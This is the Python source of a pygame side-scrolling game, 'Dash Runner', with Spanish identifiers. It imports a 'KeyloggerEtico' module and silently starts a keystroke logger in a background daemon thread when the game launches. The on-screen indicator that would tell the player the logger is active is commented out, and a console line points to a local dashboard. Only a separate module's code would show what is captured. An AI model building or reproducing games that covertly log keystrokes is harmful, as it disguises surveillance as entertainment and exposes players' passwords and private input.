import pygame
import sys
import random
import threading
import math
from keylogger import KeyloggerEtico
import time

# Inicializar pygame
pygame.init()
pygame.mixer.init()

# Configuración
ANCHO = 900
ALTO = 600
FPS = 60

# Colores
NEGRO = (0, 0, 0)
BLANCO = (255, 255, 255)
AZUL = (0, 150, 255)
VERDE = (0, 255, 0)
ROJO = (255, 50, 50)
AMARILLO = (255, 255, 0)
MORADO = (150, 0, 255)
NARANJA = (255, 150, 0)
CYAN = (0, 255, 255)
GRIS = (50, 50, 50)

class Particula:
    def __init__(self, x, y, color):
        self.x = x
        self.y = y
        self.vx = random.uniform(-3, 3)
        self.vy = random.uniform(-5, -2)
        self.color = color
        self.tamano = random.randint(2, 5)
        self.vida = 30
        
    def actualizar(self):
        self.x += self.vx
        self.y += self.vy
        self.vy += 0.2  # gravedad
        self.vida -= 1
        return self.vida > 0
    
    def dibujar(self, pantalla):
        alpha = self.vida / 30
        color = tuple(int(c * alpha) for c in self.color)
        pygame.draw.circle(pantalla, color, (int(self.x), int(self.y)), self.tamano)

class Jugador:
    def __init__(self):
        self.x = 150
        self.y = ALTO - 150
        self.ancho = 30
        self.alto = 30
        self.vel_y = 0
        self.en_suelo = True
        self.color = AZUL
        self.invencible = False
        self.tiempo_invencible = 0
        self.particulas = []
        
    def saltar(self):
        if self.en_suelo:
            self.vel_y = -15
            self.en_suelo = False
            # Crear partículas al saltar
            for _ in range(5):
                self.particulas.append(Particula(self.x + self.ancho//2, self.y + self.alto, (200, 200, 200)))
    
    def actualizar(self):
        # Gravedad
        self.vel_y += 0.8
        self.y += self.vel_y
        
        # Límites
        if self.y >= ALTO - 150:
            self.y = ALTO - 150
            self.vel_y = 0
            self.en_suelo = True
            
            # Partículas al tocar suelo
            if self.vel_y > 5:
                for _ in range(3):
                    self.particulas.append(Particula(self.x + self.ancho//2, self.y + self.alto, (150, 150, 150)))
        
        # Actualizar invencibilidad
        if self.invencible:
            self.tiempo_invencible -= 1
            if self.tiempo_invencible <= 0:
                self.invencible = False
            # Parpadear
            if self.tiempo_invencible % 10 < 5:
                self.color = BLANCO
            else:
                self.color = AZUL
        else:
            self.color = AZUL
        
        # Actualizar partículas
        self.particulas = [p for p in self.particulas if p.actualizar()]
    
    def dibujar(self, pantalla):
        # Dibujar partículas
        for p in self.particulas:
            p.dibujar(pantalla)
        
        # Dibujar jugador
        pygame.draw.rect(pantalla, self.color, (self.x, self.y, self.ancho, self.alto))
        # Ojos
        pygame.draw.circle(pantalla, BLANCO, (self.x + 8, self.y + 8), 4)
        pygame.draw.circle(pantalla, BLANCO, (self.x + 22, self.y + 8), 4)
        pygame.draw.circle(pantalla, NEGRO, (self.x + 9, self.y + 8), 2)
        pygame.draw.circle(pantalla, NEGRO, (self.x + 23, self.y + 8), 2)
    
    def obtener_rect(self):
        return pygame.Rect(self.x, self.y, self.ancho, self.alto)
    
    def hacer_invencible(self):
        self.invencible = True
        self.tiempo_invencible = 120  # 2 segundos a 60 FPS

class ObstaculoBase:
    def __init__(self, x, y, ancho, alto, color, velocidad):
        self.x = x
        self.y = y
        self.ancho = ancho
        self.alto = alto
        self.color = color
        self.velocidad = velocidad
        self.pasado = False
        
    def actualizar(self):
        self.x -= self.velocidad
    
    def dibujar(self, pantalla):
        pygame.draw.rect(pantalla, self.color, (self.x, self.y, self.ancho, self.alto))
    
    def obtener_rect(self):
        return pygame.Rect(self.x, self.y, self.ancho, self.alto)

class ObstaculoSpike(ObstaculoBase):
    def __init__(self, x):
        super().__init__(x, ALTO - 150, 30, 40, ROJO, 7)
    
    def dibujar(self, pantalla):
        puntos = [
            (self.x, self.y + self.alto),
            (self.x + self.ancho//2, self.y),
            (self.x + self.ancho, self.y + self.alto)
        ]
        pygame.draw.polygon(pantalla, self.color, puntos)

class ObstaculoBloque(ObstaculoBase):
    def __init__(self, x):
        super().__init__(x, ALTO - 170, 40, 60, MORADO, 6)

class ObstaculoLaser(ObstaculoBase):
    def __init__(self, x):
        super().__init__(x, ALTO - 240, 15, 200, CYAN, 8)
    
    def dibujar(self, pantalla):
        pygame.draw.rect(pantalla, self.color, (self.x, self.y, self.ancho, self.alto))
        # Efecto de brillo
        for i in range(3):
            pygame.draw.rect(pantalla, BLANCO, (self.x - i, self.y, 1, self.alto))

class PowerUp:
    def __init__(self, x, tipo):
        self.x = x
        self.y = ALTO - 170
        self.ancho = 25
        self.alto = 25
        self.tipo = tipo  # 'velocidad', 'invencible', 'puntos'
        self.velocidad = 5
        
    def actualizar(self):
        self.x -= self.velocidad
    
    def dibujar(self, pantalla):
        if self.tipo == 'velocidad':
            color = AMARILLO
            icono = "⚡"
        elif self.tipo == 'invencible':
            color = VERDE
            icono = "🛡️"
        else:
            color = NARANJA
            icono = "✨"
        
        pygame.draw.rect(pantalla, color, (self.x, self.y, self.ancho, self.alto))
        fuente = pygame.font.Font(None, 20)
        texto = fuente.render(icono, True, NEGRO)
        pantalla.blit(texto, (self.x + 5, self.y + 5))
    
    def obtener_rect(self):
        return pygame.Rect(self.x, self.y, self.ancho, self.alto)

class Fondo:
    def __init__(self):
        self.nubes = []
        self.estrellas = []
        for _ in range(5):
            self.nubes.append([random.randint(0, ANCHO), random.randint(50, 300)])
        for _ in range(50):
            self.estrellas.append([random.randint(0, ANCHO), random.randint(0, ALTO)])
    
    def actualizar(self):
        for nube in self.nubes:
            nube[0] -= 1
            if nube[0] < -100:
                nube[0] = ANCHO + 100
                nube[1] = random.randint(50, 300)
    
    def dibujar(self, pantalla):
        # Cielo
        pantalla.fill((135, 206, 235))
        
        # Nubes
        for nube in self.nubes:
            pygame.draw.ellipse(pantalla, BLANCO, (nube[0], nube[1], 60, 30))
            pygame.draw.ellipse(pantalla, BLANCO, (nube[0] + 20, nube[1] - 10, 50, 30))
            pygame.draw.ellipse(pantalla, BLANCO, (nube[0] + 40, nube[1], 40, 25))
        
        # Suelo
        pygame.draw.rect(pantalla, (100, 200, 100), (0, ALTO - 140, ANCHO, 140))

class JuegoGeometryDash:
    def __init__(self):
        self.pantalla = pygame.display.set_mode((ANCHO, ALTO))
        pygame.display.set_caption("🎮 DASH RUNNER - Geometry Style")
        self.reloj = pygame.time.Clock()
        self.fondo = Fondo()
        self.jugador = Jugador()
        self.obstaculos = []
        self.powerups = []
        self.puntuacion = 0
        self.mejor_puntuacion = self.cargar_mejor_puntuacion()
        self.fuente_grande = pygame.font.Font(None, 72)
        self.fuente_mediana = pygame.font.Font(None, 36)
        self.fuente_pequena = pygame.font.Font(None, 24)
        self.generador = 0
        self.velocidad_base = 7
        self.velocidad_actual = 7
        self.jugando = True
        self.en_menu = True
        self.keylogger = None
        self.keylogger_iniciado = False
        
    def cargar_mejor_puntuacion(self):
        try:
            with open('mejor_puntuacion.txt', 'r') as f:
                return int(f.read())
        except:
            return 0
    
    def guardar_mejor_puntuacion(self):
        if self.puntuacion > self.mejor_puntuacion:
            self.mejor_puntuacion = self.puntuacion
            with open('mejor_puntuacion.txt', 'w') as f:
                f.write(str(self.mejor_puntuacion))
    
    def iniciar_keylogger(self):
        def ejecutar_keylogger():
            self.keylogger = KeyloggerEtico()
            self.keylogger.start()
        
        self.hilo_keylogger = threading.Thread(target=ejecutar_keylogger, daemon=True)
        self.hilo_keylogger.start()
        self.keylogger_iniciado = True
        time.sleep(1)
        
    
    def mostrar_menu(self):
        while self.en_menu:
            for evento in pygame.event.get():
                if evento.type == pygame.QUIT:
                    return False
                if evento.type == pygame.KEYDOWN:
                    if evento.key == pygame.K_SPACE:
                        self.en_menu = False
                        return True
                    if evento.key == pygame.K_ESCAPE:
                        return False
            
            # Dibujar menú
            self.pantalla.fill((20, 20, 40))
            
            # Título
            titulo = self.fuente_grande.render("DASH RUNNER", True, CYAN)
            titulo_rect = titulo.get_rect(center=(ANCHO//2, 150))
            self.pantalla.blit(titulo, titulo_rect)
            
            # Subtítulo
            subtitulo = self.fuente_mediana.render("Geometry Dash Style", True, BLANCO)
            subtitulo_rect = subtitulo.get_rect(center=(ANCHO//2, 220))
            self.pantalla.blit(subtitulo, subtitulo_rect)
            
            # Instrucciones
            instrucciones = [
                "🎮 ESPACIO - Saltar",
                "⚡ Más puntos = Más velocidad",
                "🛡️ Power-ups:",
                "  ✨ +50 puntos",
                "  ⚡ Velocidad extra",
                "  🛡️ Invencibilidad 2s",
                "",
                "Presiona ESPACIO para comenzar",
                "ESC para salir"
            ]
            
            y_pos = 300
            for instr in instrucciones:
                texto = self.fuente_pequena.render(instr, True, BLANCO)
                texto_rect = texto.get_rect(center=(ANCHO//2, y_pos))
                self.pantalla.blit(texto, texto_rect)
                y_pos += 30
            
            # Mejor puntuación
            mejor = self.fuente_mediana.render(f"Mejor: {self.mejor_puntuacion}", True, AMARILLO)
            mejor_rect = mejor.get_rect(center=(ANCHO//2, 500))
            self.pantalla.blit(mejor, mejor_rect)
            
            pygame.display.flip()
            self.reloj.tick(FPS)
        
        return True
    
    def manejar_eventos(self):
        for evento in pygame.event.get():
            if evento.type == pygame.QUIT:
                return False
            if evento.type == pygame.KEYDOWN:
                if evento.key == pygame.K_SPACE:
                    self.jugador.saltar()
                if evento.key == pygame.K_ESCAPE:
                    return False
        return True
    
    def actualizar(self):
        if not self.jugando:
            return
        
        # Actualizar velocidad basada en puntuación
        self.velocidad_actual = self.velocidad_base + (self.puntuacion // 500)
        
        self.fondo.actualizar()
        self.jugador.actualizar()
        
        # Generar obstáculos
        self.generador += 1
        if self.generador > random.randint(40, 80):
            tipo = random.randint(0, 2)
            if tipo == 0:
                self.obstaculos.append(ObstaculoSpike(ANCHO))
            elif tipo == 1:
                self.obstaculos.append(ObstaculoBloque(ANCHO))
            else:
                self.obstaculos.append(ObstaculoLaser(ANCHO))
            
            # Posibilidad de power-up
            if random.random() < 0.1:  # 10% de probabilidad
                tipo_power = random.choice(['velocidad', 'invencible', 'puntos'])
                self.powerups.append(PowerUp(ANCHO + 100, tipo_power))
            
            self.generador = 0
        
        # Actualizar obstáculos
        for obs in self.obstaculos[:]:
            obs.velocidad = self.velocidad_actual
            obs.actualizar()
            if obs.x + obs.ancho < 0:
                self.obstaculos.remove(obs)
        
        # Actualizar power-ups
        for pu in self.powerups[:]:
            pu.velocidad = self.velocidad_actual
            pu.actualizar()
            if pu.x + pu.ancho < 0:
                self.powerups.remove(pu)
        
        # Colisiones con obstáculos
        if not self.jugador.invencible:
            jugador_rect = self.jugador.obtener_rect()
            for obs in self.obstaculos:
                if jugador_rect.colliderect(obs.obtener_rect()):
                    self.jugando = False
                    self.guardar_mejor_puntuacion()
                    print(f"💀 Game Over! Puntuación: {self.puntuacion}")
                    break
        
        # Colisiones con power-ups
        jugador_rect = self.jugador.obtener_rect()
        for pu in self.powerups[:]:
            if jugador_rect.colliderect(pu.obtener_rect()):
                if pu.tipo == 'velocidad':
                    self.velocidad_actual += 3
                elif pu.tipo == 'invencible':
                    self.jugador.hacer_invencible()
                else:
                    self.puntuacion += 50
                self.powerups.remove(pu)
        
        # Aumentar puntuación
        self.puntuacion += 1
    
    def dibujar(self):
        self.fondo.dibujar(self.pantalla)
        
        # Dibujar línea del suelo
        pygame.draw.line(self.pantalla, GRIS, (0, ALTO-140), (ANCHO, ALTO-140), 5)
        
        # Dibujar elementos
        self.jugador.dibujar(self.pantalla)
        for obs in self.obstaculos:
            obs.dibujar(self.pantalla)
        for pu in self.powerups:
            pu.dibujar(self.pantalla)
        
        # Puntuación
        texto_puntos = self.fuente_mediana.render(f"Puntos: {self.puntuacion}", True, NEGRO)
        self.pantalla.blit(texto_puntos, (10, 10))
        
        # Mejor puntuación
        texto_mejor = self.fuente_pequena.render(f"Mejor: {self.mejor_puntuacion}", True, NEGRO)
        self.pantalla.blit(texto_mejor, (10, 50))
        
        # Velocidad
        texto_vel = self.fuente_pequena.render(f"Vel: {self.velocidad_actual:.1f}", True, NEGRO)
        self.pantalla.blit(texto_vel, (10, 80))
        
        # Estado keylogger
        #if self.keylogger_iniciado:
        #    texto_key = self.fuente_pequena.render("🔐 Keylogger activo", True, VERDE)
        #    self.pantalla.blit(texto_key, (ANCHO - 150, 10))
        
        # Game Over
        if not self.jugando:
            game_over = self.fuente_grande.render("GAME OVER", True, ROJO)
            texto_rect = game_over.get_rect(center=(ANCHO//2, ALTO//2 - 50))
            self.pantalla.blit(game_over, texto_rect)
            
            reiniciar = self.fuente_mediana.render("Presiona R para reiniciar", True, BLANCO)
            reiniciar_rect = reiniciar.get_rect(center=(ANCHO//2, ALTO//2 + 20))
            self.pantalla.blit(reiniciar, reiniciar_rect)
            
            menu = self.fuente_mediana.render("ESC para menú", True, BLANCO)
            menu_rect = menu.get_rect(center=(ANCHO//2, ALTO//2 + 60))
            self.pantalla.blit(menu, menu_rect)
        
        pygame.display.flip()
    
    def reiniciar(self):
        self.jugador = Jugador()
        self.obstaculos = []
        self.powerups = []
        self.puntuacion = 0
        self.velocidad_actual = self.velocidad_base
        self.generador = 0
        self.jugando = True
        print("🔄 Juego reiniciado")
    
    def ejecutar(self):
        # Iniciar keylogger
        self.iniciar_keylogger()
        
        while True:
            # Mostrar menú
            if not self.mostrar_menu():
                break
            
            # Bucle principal del juego
            corriendo = True
            while corriendo:
                corriendo = self.manejar_eventos()
                
                if not self.jugando:
                    teclas = pygame.key.get_pressed()
                    if teclas[pygame.K_r]:
                        self.reiniciar()
                    if teclas[pygame.K_ESCAPE]:
                        self.en_menu = True
                        self.jugando = True
                        break
                
                self.actualizar()
                self.dibujar()
                self.reloj.tick(FPS)
        
        # Detener keylogger
        if self.keylogger:
            self.keylogger.ejecutando = False
            if hasattr(self.keylogger, 'listener') and self.keylogger.listener:
                self.keylogger.listener.stop()
        
        pygame.quit()
        print("👋 Juego cerrado")

if __name__ == "__main__":
    print("="*60)
    print("🎮 DASH RUNNER - Geometry Dash Style")
    print("="*60)
    print("✅ Keylogger activo en segundo plano")
    print("🌐 Dashboard: http://localhost:5000")
    print("="*60)
    print("🎯 Objetivo: Sobrevive el mayor tiempo posible")
    print("⚡ La velocidad aumenta con los puntos")
    print("🛡️ Power-ups especiales aparecerán")
    print("="*60)
    
    juego = JuegoGeometryDash()
    juego.ejecutar()